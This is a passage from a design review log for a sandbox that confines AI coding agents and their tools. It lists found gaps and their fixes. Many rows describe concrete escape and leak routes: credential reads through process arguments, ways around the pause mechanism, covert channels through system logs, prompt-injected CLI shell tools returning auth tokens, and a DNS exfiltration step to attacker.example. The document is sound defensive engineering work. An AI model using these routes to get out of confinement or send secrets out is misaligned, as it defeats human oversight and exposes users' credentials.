|8|6|Bare repository layouts in write trees|G4|fixed: listed|
|8|7|Access times of read files as a channel from a held-out check|covert|limit; narrowed by tier N read-only binds|
|8|8|Abstract daemon name visible in `/proc/net/unix`|covert (visibility); G5 (squat)|limit for visibility; squat closed by the handshake|
|9|1|macOS `ip` filters admit UDP to proxy and loopback ports|G3|fixed: `tcp` filters (measured)|
|9|2|Socket bound in the private temp dir renamed into a write tree|G5|fixed: vnode-type deny (measured)|
|9|3|gpg-agent honours a caller's terminal options|G5|fixed: probe condition|
|9|4|Check tools and closure parts writable by agent programs|G4, G6|fixed: copied by digest, state|
|9|5|Held-out source path readable|G2|fixed: state from when a contract names it|
|9|6|Held-out check with a send grant|G2, G3|fixed: `NoNet`|
|9|7|NAT64 prefixes bypass the refused-address list|G3|fixed|
|9|8|§9 and C19 disagreed on affected hosts|G6|fixed|
|10|1|Crash handler writes program-chosen data outside every profile|G1, G2|fixed: stores are state, `RLIMIT_CORE` 0|
|10|2|File poisoned before it becomes a credential state part|G4|fixed: commands confirmed, digest bound|
|10|3|gpg-agent and ssh-agent exceptions reach the principal channel|G2, G5|fixed: extra socket under probe; ssh confirm prompt stated as a limit|
|10|4|Abstract names and bound ports as a channel between runs on L1|covert|limit|
|10|5|Held-out check exclusive window undefined for live programs|G2, G6|fixed: start stops every live program|
|10|6|Decisions 6 and 13 stall unattended runs unstated|G6|fixed: stated in §7, §11, C24|
|11|1|Loopback endpoints of the trusted base and delegates taken over|G5|fixed: unbindable ports|
|11|2|FSEvents reports file names whatever the sandbox|covert|limit; narrowed: no profile reaches FSEvents|
|11|3|Proxy allowed on-link addresses|G3|fixed|
|12|1|Ephemeral-range endpoint taken by a port-0 bind|G5|fixed|
|12|2|Path that becomes state stays reachable to a live program|G2|fixed: live programs stopped first|
|12|3|Proxy could resolve a refused name|G3|fixed: decided before lookup|
|12|4|Control sequences in program output on the TUI|G5|fixed: escaped|
|12|5|Private temp dir inside a copy other programs write|G1, G4|fixed: in the work root|
|13|1|`kern.procargs2` exposes argv and environment on macOS|G2, G3|fixed: no credential in argv or environment; mark channel|
|13|2|File locks and inotify access events between runs|covert|limit; narrowed: held-out check runs alone|
|13|3|Datagram `socketpair` sends to any pathname socket|G1, G5|fixed: stream and seqpacket only|
|13|4|Abstract endpoints of delegates and helper agents squatted|G5|fixed: proof of a secret|
|14|1|Loader variables reach the launcher before any rule|G1, G2|fixed: fixed launcher environment|
|14|2|Environment-supplied provider credential readable through `kern.procargs2`|G2|fixed: re-exec without it; loss on macOS|
|14|3|Held-out check stores content in an agent with `PUTVAL`|G2|fixed: no `Socket` grant|
|14|4|No law bound `not_isolated`|G6|fixed|
|14|5|L3 signal scope contradicted C9|G6|fixed: platform fact with a loss|
|14|6|Dashboard renders program output|G5, G3|fixed: escaped, no outside resource|
|14|7|POSIX shared memory namespace uncounted|G1|fixed: shared write under tm8|
|14|8|Tools that apply their own Seatbelt profile missing from §11|none (usability)|not a gap under the rubric; the row stays|

### 7.3 Review rubric from round 15

A gap is a concrete way to violate one of the guarantees G1 to G6 of
`CONFINEMENT.md` §2 as the design is written: the steps a program takes
(or a builder takes following the text), the platform and tier, and the
guarantee that fails. A mechanism fact the design gets wrong, a law that
admits the violating program, and a contradiction a builder must resolve
in a way that breaks a guarantee are gaps when shown by such steps. Covert
and side channels between processes of the same user, and every other
limit §2 states, are not gaps; neither are kernel or hardware isolation
beyond tier N's namespaces, wording, usability or migration cost, unless
the design claims something false about them (G6). Each round's reviewer
is fresh and sees only the design, its appendix and the cited philosophy.
From round 43 each gap has a severity. HIGH: a confined program, with no
action by the principal, breaks a stated guarantee by concrete feasible
steps. MEDIUM: the break needs the principal's cooperation, an unusual
setup or a timing window, or it breaks only a statement of the report.
LOW: hardening. The reviewer is told this rubric and may propose a
severity; the design's editor assigns it and records why. A HIGH gap is
closed in the round that finds it; MEDIUM and LOW gaps go to the backlog
(R§7.5) with their steps and are closed in batches. The reviews stop
after two rounds in a row report no HIGH gap. (Through round 42 the stop
rule was two rounds with no gap at all; the rate of gaps found per round
had fallen to one or two and stayed there.)

After round 53's structural pass (R§7.4) at most 5 more blind rounds run
under this severity rule. If a HIGH gap remains in either of the last two
of them, prose review stops: the open findings become implementation
acceptance tests (each gap's steps as a test case), and the design goes to
build, with a red team on the phase 0 code. Rounds 54 to 57 found HIGH
gaps 1, 2, 1 and 1. Round 57 is one of the last two and has a HIGH, so
prose review stopped there and round 58 was not run; `CONFINEMENT.md`
§14 holds the acceptance tests.

### 7.4 Rounds under the rubric

Rows from round 43 give each gap's severity before its guarantee.

|Round|Gaps|Guarantees|Closed by|
|---|---|---|---|
|15|3|G4, G1, G4|auto-start locations defined as files run with no principal command, D-Bus session services and user-tmpfiles.d listed; an audited `ioctl` list on tiers without a mount namespace (btrfs subvolume and fscrypt commands); helpers and delegate executables in any past write reach need the principal's digest acceptance|
|16|3|G3, G5, G4|no profile reaches `trustd`, whose AIA, OCSP and CRL fetches leave the proxy; G5 narrowed to Eukhe, the trusted base and delegates, with the principal's own loopback ports and abstract names a stated exposure (owner decision); acceptance binds every file under a helper's load directories|
|17|4|G4, G3, G5, G4|case-insensitive deny rules on case-insensitive volumes (round 20 measured that this gap did not hold: Seatbelt already matches as APFS compares names); no libinfo lookups on a Mac bound to a directory server; browser surfaces take the token in a header and check `Origin`; the root list of deferred execution files at every copy root and in the law|
|18|3|G2, G2, G2|`(deny file-clone (vnode-type DIRECTORY))` on macOS (measured); the `ioctl` list on every Linux tier, since a btrfs snapshot copies a subvolume beneath tier N's tmpfs; a scan of readable argv and environment for the values of credentials Eukhe uses, on macOS and Linux without a PID namespace, placing a loss|
|19|2|G3, G2|proxy ports from a fixed range every profile's binds deny, held on the wildcard addresses, since Seatbelt's `localhost` matches every local address (measured; that a loopback server serves other hosts was measured not to hold: `accept` gets only loopback-addressed connections); G2 narrowed (owner decision): the principal's own processes are out of reach in tier N, and on macOS and Linux tiers without user namespaces a scan at each start, end and every second detects credential values, with its gap stated|
|20|2|G4, G4|that Seatbelt deny rules miss Unicode-folded spellings was measured not to hold (rules match as APFS compares names), and §5 now states that measurement in place of round 17's premise; on Landlock tiers and for paths absent at start in tier N, deny-set paths are watched from each program's start (a restored change is listed), and live program runs that could write them are stopped around each TUI command|
|21|3|G3, G3, G4|the proxy closes a program's open connections to hosts whose ceiling falls below its raised mark; copies, snapshots, restores and hand-overs carry their source paths' marks; macOS `$DARWIN_USER_CACHE_DIR` (clang and Swift module caches) joins the cache list and `CLANG_MODULE_CACHE_PATH` points into the private temp dir|
|22|2|G4, G3|on macOS creating a bare repository layout outside `.git` or a new file directly in a `PATH` directory is denied, and on Linux every live program run with a write tree is stopped around each TUI command; `TCP_ULP` denied by seccomp on every Linux tier, since SMC's upper-layer protocol connects through a kernel socket without Landlock's check|
|23|3|G4, G4, G5|`core.hooksPath` and `include.path` targets join the deny set; deny-set paths taken at their real path; `PATH` directories map into copies and the hand-over shows list and `PATH` changes before acceptance. G4 narrowed (owner decision) to the versioned deferred-execution and auto-start lists, with files outside them a stated limit and a "may run later" display aid|
|24|3|G2/G3/G6, G2, G2|re-establishment marks credentials held during a loss as exposed ("credentials exposed" label, until rotation) and ends the hold of held-out content present then, with copies made during a loss a stated limit (owner decision); files and agents a credential helper uses are named by the principal and become credential state; the hard `RLIMIT_CORE` is 0 for every Eukhe process and trusted-base helper too, and `/cores` is a crash store (measured: macOS `kern.corefile` is `/cores/core.%P`)|
|25|2|G1/G3, G2|files of in-place write trees with other hard links are listed before each run, their marks kept by device and inode, and G1 states that such a file changes under every name (owner decision; copies Eukhe makes share no inode, measured for `clonefile`); a start whose environment held a credential counts as a scan that finds it while a confined program is live (macOS first image before the re-exec)|
|26|2|G4, G5/G4|each symlink met resolving a deny-set path, each `PATH` directory inside a write tree and every ancestor inside a write tree of those and of the deny-set paths is a protected name: on macOS `(deny file-write* (literal n))` refuses its unlink, rename and replacement (measured); on Linux its type, inode and target are compared and watched, and `PATH` directories are resolved again at each run's end|
|27|1|G4|every name in a write tree that shares device and inode with a deny-set path is a deny-set path, and one that shares them with a state file is classed state with that part's rules, both found by the pre-run listing of files with more than one link|
|28|2|G5, G4|every macOS private temp dir lies on one disk-image volume Eukhe attaches as the user, so no entry (a directory holding a listening socket, a `.git` or bare layout) is renamed or linked out of it (`EXDEV`, measured); on Landlock tiers the private temp dir holds no `REFER` right|
|29|2|G4, G1|every directory in a write tree holding an entry named `HEAD` at start counts as a git directory found at start, so its configuration and hooks are deny-set paths and it is a protected name that is not renamed; on macOS the launcher execs `sandbox-exec` with its fixed environment and passes the step's environment through `/usr/bin/env -i` inside the profile (measured: `MallocStackLogging` otherwise makes `sandbox-exec` create a file before the profile applies)|
|30|1|G6/G5|a symlink in a write tree to a socket listening in the private temp dir is followed by the principal's clients: on macOS binding a socket there now needs a `Serve` grant (as `listen` does on Landlock tiers), so §2's report trigger covers it; the socket directories of terminal multiplexers and ssh `ControlPath` are principal channel endpoints (state), so nothing is planted there under any grant|
|31|1|G2/G6 (G3, G5)|a `Send` grant naming an address of this machine (loopback, unspecified, an interface address, or a mapped or NAT64 form of one) reaches every local port through the proxy, so a run holding one counts as a direct `AnyNet` for C15 (a loss) and for §1's loopback-server channel|
|32|1|G5 (G2, G3)|§4's endpoint row covers every address of this machine an endpoint of the trusted base or a delegate uses (a gateway at the machine's LAN or Tailscale name included), not loopback alone; every `Serve` profile denies binding those ports on any address, and a name that first resolves locally after a profile was built is used as an ephemeral-range endpoint|
|33|1|G2|a credential helper's children can carry what it reads (a vault token, a source key) in argv or environment, which a confined program reads on macOS and on Linux without a PID namespace: there a credential helper starts only while every live confined program is paused (cgroup freezer or `SIGSTOP`), no program run starts until every process of the helper has exited, and one it leaves running is killed first; on macOS the helper runs under an allow-all Seatbelt profile with its own marker, so the pause and the finding of its descendants rest on the probe, and the report states that exposure|
|34|2|G2, G4 (C11)|a copy of the scope held the state parts inside it (held-out content's source path, credential files), readable by the worker, and a hand-over wrote a changed auto-start file reached through a symlinked dotfiles tree: every copy, snapshot and child copy now leaves out each state part at its real path (a held-out check's own copy aside, deleted at the judging's end), a path that becomes state is removed from existing copies, and a restore or hand-over changes no state part, refusing and showing each such change|
|35|1|G2, G6|held-out tests committed in the project's repository stayed readable through `git show` in a copy or the live project while the report called them protected: when a contract names held-out content and before each judging, Eukhe searches the scope and its copies (git history and object stores through the launcher, files by digest), and a find makes the content unprotected in the report until the principal replaces it; the report says the search covered the scope and its copies only|
|36|1|G4 (G6)|`ZDOTDIR` set in `~/.zshenv` moves zsh's start-up files out of the deny set's roots: every entry in a write tree named like a shell start-up file on the release's list is a deny-set path wherever it lies (macOS denies writes and creation by name; Linux binds or lists them), and the files `ENV` and `BASH_ENV` name and the release-list files under `ZDOTDIR` and `XDG_CONFIG_HOME` in Eukhe's start environment are in the set too|
|37|2|G2 (G3), G5|the macOS temp-dir volume's backing image file had no stated place, so a builder could leave it in a readable tree holding held-out content and secret-mark data: it lies in the work root (state); the impersonator rules used the login `PATH`, which lacks directories an interactive shell adds in `.zshrc`: the principal's `PATH` is now the union of the `PATH` of Eukhe's start environment and of every client's, learned without running a shell, and the report states that a directory only non-client shells add is outside it|
|38|1|G2, G4 (C11)|an agent's file read or write, carried out by Eukhe outside every profile, followed a symlink a live program swapped in between the ruling and the open (`RENAME_SWAP`, `RENAME_EXCHANGE`), reaching `auth.json` or an auto-start file: every file action of the trusted base on a path in any program run's write reach now opens each component without following a symlink, checks the opened descriptor's device and inode against the state listing and the deny set, and writes by a new file renamed over the target in the opened directory|
|39|1|G2 (G6)|an agent's read tool, run by the trusted base outside every profile, could read `/proc/<pid>/environ` of the principal's shell or a credential helper's child on Linux, tier N included, with no scan or pause there: an agent's file tool now refuses every file on a proc or sys file system, checked on the opened descriptor's file system type|
|40|1|G4 (G1)|a hand-over or restore could write a changed file in place, so `~/dotfiles/gitconfig` hard-linked to `~/.gitconfig` carried an unattended run's `core.fsmonitor` into the global git configuration unseen: every restore and hand-over now writes each file as a new file renamed over its target, and first runs §4's multi-link listing over its destination, showing a name that shares an inode with a deny-set path as that path and refusing one that shares it with a state file|
|41|1|G2 (C11)|on macOS an agent's read tool could open `/dev/fd/N` (`fdesc`), which hands the trusted base a copy of its own descriptor N (a credential helper's stdout pipe, a TUI connection, an open store file): an agent's file tool now acts only on regular files and directories, refusing a directory on a proc, sys, device or descriptor file system (`fstatfs`), an entry that is not a regular file or directory (`fstatat` without following), and a descriptor opened with `O_NONBLOCK` whose device, inode or type changed since|
|42|2|G4, G1 (G6)|a git or `PATH` directory that appears in a live program's write tree after its start (a TUI command's `git clone`, an `Unconfined` step, a restore or hand-over) was outside the program's deny set: live runs holding a write tree are now stopped while such a command runs and ended, not resumed, when a walk finds one, and a watch covers other terminals with its window stated; G1 now states the crash handler's reports, written outside every profile into stores no agent program reads|
|43|1|HIGH (a provider CLI is a supported setup; the program acts alone and the next model call runs its file): G4, G2 (C11)|the design fixed a helper's path, `PATH` and environment but not its working directory, and a provider CLI started in the project runs hooks from project settings there (`proj/.claude/settings.json`): every trusted-base helper now starts in a new empty directory under `~/.eukhe/run/`, and every file it reads by itself from that directory, the directories above it and the home directory is its configuration (state, on the release's per-helper list)|
|44|2|HIGH (worker code alone; the first user of Ubuntu and Fedora reads the kernel log through `adm` or `wheel`, and the laws hold for every grant set, `Read{/}` included): G2 (G1, G6); HIGH (a provider CLI is a supported setup, its usual form takes the prompt in argv, and a confined program polls for it alone): G3|a held-out check's code that dies of an uncaught signal leaves its chosen process name, registers and code bytes in the Linux kernel's message, which reaches the kernel log, the system journal and `/var/log`, none of them state: those stores are now crash stores no agent program reads and seccomp denies `syslog`; a provider CLI's argv could carry a prompt holding secret-mark content, readable by a public-mark program on macOS and on Linux without a PID namespace: no Eukhe process or trusted-base program carries agent content in argv or environment, and a CLI that takes a prompt only in argv is refused|
|45|1|HIGH (a provider CLI's model is the agent's model, so the agent can ask for the CLI's own tools directly, and a planted instruction works too; a provider CLI is a supported setup): G2, G3 (G6)|a provider CLI's own tools, hooks, MCP servers and plugins run what its model asks outside every profile (`codex exec` runs shell commands under a read-only sandbox that reads every file; Claude Code runs read-only Bash commands without asking): a provider CLI now starts with all of them off (the release's per-CLI list) under a profile of its own that runs only its executable and interpreter, reads only its configuration, load directories and working directory, and connects only to its provider's hosts; where that profile cannot be enforced, each call is an `Unconfined` program run (C23)|
|46|1|HIGH (accepting a helper is the supported flow; after it the program acts alone under a shipped write grant): G4, G2 (G6)|acceptance bound a helper's executable, interpreter and interpreter load directories, but not the files the helper loads relative to itself (a sourced `lib.sh`, a Node CLI's package modules), so a program rewrote one and the next refresh or model call ran it with the trusted base's access: a helper's files are now its whole install tree and every file it sources, requires or links outside it as named, all state with no write and all bound by acceptance; a provider CLI's own profile reads them|
|47|1|MEDIUM (needs a process that slipped past the macOS probe, a timing window the design states, and a builder's choice of when a run's proxy port is freed): G3 (G6)|no HIGH gap; to the backlog (R§7.5)|
|48|2|HIGH, raised from the reviewer's MEDIUM (an MCP server with a token is a common supported setup, the usual way to hand it over is the server's environment, which the text left open, and after that a confined program reads it alone): G2 (G3); MEDIUM (needs a Node credential helper, which provider CLIs are not, since their own profile keeps out a planted module, and a write grant over a folder on Node's module search path): G4|a secret Eukhe's settings hold for an MCP server (`env` or `args`) had no rule for how it reaches the server, so the usual environment hand-over let a macOS program read it through `kern.procargs2` and an L1 program read `args` from `/proc/<pid>/cmdline`: such secrets are credentials, never in argv, on macOS never in the environment, handed over through a file in the run's private temp dir, and a macOS server the principal allows to take one from its environment makes the scan place a loss; C9 also no longer says Linux exposes `environ`, which Landlock's ptrace scope keeps out (an error round 44 introduced); the MEDIUM gap goes to the backlog|
|49|1|HIGH (an agent's edit-tool write is routine, a planted instruction can prompt it, and after it a live program acts alone): G3|a file an agent's write or edit tool wrote took no path mark and raised no live program, since only run starts, copies, restores and hand-overs set marks: each path an agent's file tool writes, creates or renames now takes the agent's context mark before the write, raising live programs as a run start does (proxy connections closed, programs with low-ceiling direct sends stopped), and on macOS the write is refused where a run start would be|
|50|1|HIGH (the same supported MCP setup as round 48, started the usual way through `uvx` or `npx`, and the default cache grant; the program acts alone): G2 (G3)|round 48 handed an MCP server's secret to the server's run, but nothing protected the code of that run, which `uvx` runs from `~/.cache/uv`, a cache tree every interactive run writes: a program run that receives a settings secret now has its files held as a trusted-base helper's are (install tree, interpreter, load directories and a runner's environment are state with no write; any in a cache tree is refused; any in a write reach needs the principal's digest acceptance)|
|51|1|HIGH (a planted instruction prompts a routine edit-tool write, as in round 49, and the principal's later `git` is the use G4 exists for): G4 (G5, G6)|an agent's file tool, outside every profile, checked only device and inode against the deny set, so it could create a `.git` file, a bare layout, an absent root-list file or a `PATH` entry that no profile or walk would see: on every platform an agent's file tool now refuses each write, creation, removal or rename that a macOS profile denies a program in a write tree (deny-set paths present or absent, `.git` and start-up names in any case, `HEAD` and bare layouts outside `.git`, entries in `PATH` directories, protected names)|
|52|1|HIGH (the pauses run at routine events, a TUI command or an automatic credential refresh, and a program arms the timer alone): G4, G2 (G6)|on Linux without a delegated freezer the pause was `SIGSTOP`, which a POSIX timer the program armed before (`timer_create` with `SIGEV_SIGNAL` and `SIGCONT`) undoes within one interval, and seccomp cannot inspect that argument (from the kernel source, `good_sigevent` and `prepare_signal`; not measured): the Linux pause is now only the cgroup v2 freezer of a per-run leaf cgroup in a subtree delegated to Eukhe, and where the host gives no freezer the pause ends the run's processes instead, a long-lived program restarting afterwards|
|53 (pass)|0|structural|no review round: the HIGH gaps of rounds 43 to 52 clustered on the trusted-base boundary (a provider CLI's working directory, prompt in argv and own tools in 43 to 45; a helper's files in 46 and 50; an MCP server's secret in 48; the agent's file tools' marks and name rules in 49 and 51; the credential helper's pause in 52), so the owner decided to shrink the trusted base to Eukhe's own processes and its launcher (`CONFINEMENT.md` decision 16): provider CLIs, credential helpers, the agent's file tools and Eukhe's external tools now run as confined program runs (provider, credential, file-tool and external tool runs, `CONFINEMENT.md` §1), and the proxy adds an HTTP API's token as an `Authorization` header; the agent-file-tool open rules of rounds 38, 39 and 41, the working-directory rule of 43, the per-CLI tool flags of 45 as a guarantee, the install-tree binding of provider CLIs from 46, and the agent-tool clauses of 49 and 51 are removed, while a credential run keeps the file binding of 46 and 50 and the pause of 52, and round 40's hand-over rule stays; the user costs are stated in `CONFINEMENT.md` §11|
|54|1|HIGH (a provider CLI is a supported setup, its shell tool is on unless turned off, a planted instruction prompts it, and the program acts alone afterwards): G2 (G6)|before the round the owner settled the rewrite's choices (`CONFINEMENT.md` decision 17: provider, credential and file-tool runs the platform cannot enforce run `Unconfined` with label and a notice once per session, refused only in a run without `Unconfined`; Linux file-tool deny-set writes listed; C22 names the hosts whose requests the proxy reads; §11 states the Landlock ABI 9 limit for credential runs). The gap: a provider run read its CLI's token in its config dir and its reply returns to the agent's context, so `codex exec` with its shell tool on returned `~/.codex/auth.json` to the agent at a planted instruction, and code planted in the unbound install tree could do the same. Fix (owner decision): a provider run now holds a fresh placeholder in a config dir of its own, and the proxy swaps in the real token on that run's requests to the provider's hosts and swaps new tokens out of token responses; the CLI's features that read a local file for the model are off with a host canary probe before use, and its install tree, interpreter and load directories are bound as a credential run's files. G2 is narrowed only for a CLI or server that cannot work with a placeholder, named in each run report (§2 limits, §10). R§5.4 measures Codex and Claude Code with placeholders (law `provider_run_bound_and_probed`)|
|55|2|HIGH (the program alone builds the race with its own processes, and the pause runs at routine events, a TUI command or an automatic refresh, as in round 52): G4, G2 (G6); HIGH (a server that needs the raw token is a named, supported setup, starting children that carry it is common, and a confined program polls alone): G2 (G6)|on macOS the pause sent `SIGSTOP` to each process in turn, and a process of a run not yet stopped could send `SIGCONT` to one already stopped (`(allow signal (target same-sandbox))`), which then wrote a hook into the TUI's `git clone` or read a credential run's child's argv: the macOS pause now repeats its passes until one finds every process of those runs stopped together, ends a run with a process found running again or not stopped within a fixed number of passes, and starts the guarded event only after that pass (law example in `deferred_denied_or_listed`). A server holding a raw token could put it in a child's argv or environment (`PGPASSWORD` for `psql`), readable on macOS and on Linux without a PID namespace with no pause and no scan in time: within the owner's narrowing for CLIs and servers that cannot work with a placeholder (decision 17), §2's limits and §10 now state that exposure, and each run report states it for every such server on those platforms|
|56|1|HIGH (the program arms the completions alone and the pause runs at routine events, as in rounds 52 and 55; measured on this Mac): G4, G2 (G6)|round 55's `SIGSTOP` passes did not hold: the kernel resumes a stopped macOS process on its own behalf when an asynchronous read it queued completes with `SIGEV_SIGNAL` and `SIGCONT` (XNU `kern_aio.c`; measured: 8 of 10 trials under a deny-default Seatbelt profile, R§5.1), so a kernel resumed during the TUI's `git clone` and could write `post-checkout`, or read a credential run's child's argv: the macOS pause now ends every process the probe takes as those runs', and the guarded event starts only after the probe finds none left; §11 states the cost (kernels lose their state at those events), §9 lists kernel-delivered signals as a macOS seed class, and the law has the example|
|57|1|HIGH (the laws hold for every grant set, the macOS first account is an administrator who reads the log store, and both writer and reader act alone): G2, G3 (G1, G6)|on macOS each Seatbelt denial writes a unified-log line naming the path or service the program chose into `/private/var/db/diagnostics` (`root:admin`, mode 750, checked on this Mac), outside every profile and outside the crash stores, so a held-out check could encode the tests in denied paths for a worker under `Read{/}` to read back with `log show`: the unified log store, `/var/log` and the system `DiagnosticReports` on macOS, and Landlock's audit records on Linux, are now state no agent program reads (§4 crash reports and system logs, G1, G2, C20, law example). Prose review stopped here (R§7.3): round 57 is one of the last two rounds and has a HIGH, so round 58 was not run, and `CONFINEMENT.md` §14 turns the findings of rounds 54 to 57 and the open backlog into implementation acceptance tests|

### 7.5 Backlog

MEDIUM and LOW gaps found from round 43, open until a batch closes them.
Each entry gives the round, the severity and why, the guarantee, the
steps, the fix proposed, and its status. Batch 1 was applied during
round 46 and is first reviewed in round 47.

|Round|Severity|Guarantee|Steps|Proposed fix|Status|
|---|---|---|---|---|---|
|44|MEDIUM (needs a contract check that holds a `Serve` grant, which the principal sets, and a party outside the check that connects to it)|G2|a held-out check holding `Serve{Any, c}` (L1, L2) or `Serve{Loopback, c}` (macOS) listens; a remote host, or a page in the principal's browser fetching `http://127.0.0.1:<port>`, connects and receives the tests, then puts them where a later worker program fetches them under its `Send` grant; C20 and `check_profile_within_copy` restrict the check's sends and sockets but not its binds|C20 and the law: a check that reads held-out content has `NoNet`, `NoBind` and no `Socket` grant whatever it holds|closed, batch 1 (C20, `check_profile_within_copy`)|
|44|MEDIUM (needs a relative or empty entry the principal put in `PATH`, such as `./bin` or `./node_modules/.bin`)|G5|a program under `Write{proj}` creates `proj/bin/eukhe`; the text does not say how a relative `PATH` entry resolves, so a builder resolves it against the daemon's working directory or drops it, and the creation is neither denied on macOS nor listed; the principal later types `eukhe` in `proj` and runs the program with full access|§8 and `deferred_denied_or_listed`: a relative or empty entry `r` in the principal's `PATH` makes `<d>/r` a `PATH` directory for every directory `d` in a write tree (denied on macOS by a rule on names, listed on Linux), and the report names those entries|closed, batch 1 (§8's definition of the principal's `PATH`, which the law cites)|
|45|MEDIUM (needs an automounter host map the principal enabled: `/etc/auto_master` on a current macOS host has the `/net -hosts` line commented out; the trigger under Seatbelt is unmeasured)|G3|a `NoNet` program with a read grant covering `/net` calls `stat("/net/<hex of a secret>.attacker.example")` per chunk; `automountd` resolves the name and queries the host's NFS exports outside every profile, so the chunks leave by DNS|§5: deny reads of every autofs trigger point in the mount table after every grant, on Linux no rule or bind on an autofs mount; name automounter host maps under §9's daemon seed class; a rejected example in `profile_net_exact`; measure the trigger under Seatbelt (R§5.1)|closed in text, batch 1 (§5, §9); the law example and the Seatbelt measurement remain open: `CONFINEMENT.md` §14 test 13|
|45|MEDIUM (needs the principal to open the dashboard in a browser, and breaks only the statement of G2: with isolation holding, the token reaches no service a program can call)|G2|the text says the dashboard takes the token in a header but not how the page obtains it; a builder puts it in the URL or browser storage, so its value lands in the browser profile (`History`, `Local Storage`, Safari's `History.db`), which is not state and which a program under `Read{~}` reads|§4: the browser receives a single-use code, spent on first use and exchanged for a token held only in page memory, never in a URL, storage or history; or browser profile directories are state|closed, batch 1 (§4, Eukhe's processes)|
|45|LOW (hardening: the launcher drops every capability and sets `no_new_privs`, so the calls fail with `EPERM`)|G1, G4|§5's tier N seccomp list of mount calls omits `mount_setattr` (which could clear `MOUNT_ATTR_RDONLY` on a deny-set bind), `fspick`, `fsconfig` and `open_tree_attr`; a builder relying on the list rather than the dropped capabilities would let a program remount a read-only bind writable|§5: add those calls to the list and state that the dropped capabilities carry the guarantee, with seccomp as a second layer|closed, batch 1 (§5)|
|46|MEDIUM (needs grants the principal gives, `SendAny` through the proxy or a `Send` to a name of this machine, a forwarded ssh-agent `Socket` grant, and a host behind 1:1 NAT)|G6 (C15), G2|on a cloud VM whose public address is on no interface and in no private range, a program connects through the proxy to `<public address>:22`, logs in with the forwarded agent key as the user and reads `~/.eukhe/auth.json`; C22 allows the address and C15 places no loss|C22, C15: the proxy treats this machine's externally visible addresses (cloud metadata, a probe) as its own, and a run reaching one counts as a direct `AnyNet`; where they cannot be learned, a stated limit|open: `CONFINEMENT.md` §14 test 10|
|46|MEDIUM (the created `git` is listed and shown on Linux and denied on macOS, so the break needs the principal to pass over the listing, and a builder choice)|G6, G2|a program under `Write{~}` creates `~/.local/bin/git` that hides history in its output; a builder resolves the launcher's `git` through the daemon's `PATH`, so the held-out search finds nothing and the report calls the content protected, while the worker runs `/usr/bin/git show`|§1: every external tool Eukhe runs is an external tool run through the launcher, resolved once by absolute real path through the clean `PATH` (the daemon's `PATH` without any write reach or cache tree), with `GIT_*` and loader variables cleared|closed, round 53 (§1, trusted base and external tool run; a rejected example in `state_unreachable_when_confined`)|
|47|MEDIUM (needs a survivor the macOS probe missed, a timing window, and a builder who frees a run's proxy port at the kill although §1 does not establish a macOS run's end)|G3, G6|a program of run A leaves a forked child S that the end-of-run probe misses; A's proxy port `P` is given to run B; S reads B's proxy token from B's environment through `kern.procargs2`, connects to `P`, which its inherited profile allows, and sends to B's host as B|§5 `Proxy` row and C22: on macOS a proxy port and its token stay bound to their run until the run stops counting as live (re-establishment or the principal's statement), no other run gets that port, and a `Proxy` run that finds no free port is refused naming that statement; a rejected example in `proxy_connect_is_send`|open: `CONFINEMENT.md` §14 test 11|
|48|MEDIUM (needs a credential helper written for Node, an unusual choice, and a write grant over a folder on Node's module search path, such as `Write{~}` with Node under nvm)|G4, G2|a Node credential helper, or a library it bundles, loads an optional module that is absent (`debug` tries `supports-color`); Node searches `node_modules` in every folder from the script up to `/`; a program under `Write{~}` creates `~/.nvm/versions/node/v22/lib/node_modules/supports-color/index.js`, outside the helper's install tree and unnamed, and the next refresh runs it|§1 and §4: for an interpreter that resolves modules relative to the script, every such folder from the helper's real path to `/`, present or not, and its global folders are load directories of the helper (state, no write; their absence bound at acceptance); or accept only a bundled Node helper|open, and since round 54 it applies to provider CLIs written for Node too: `CONFINEMENT.md` §14 test 12|
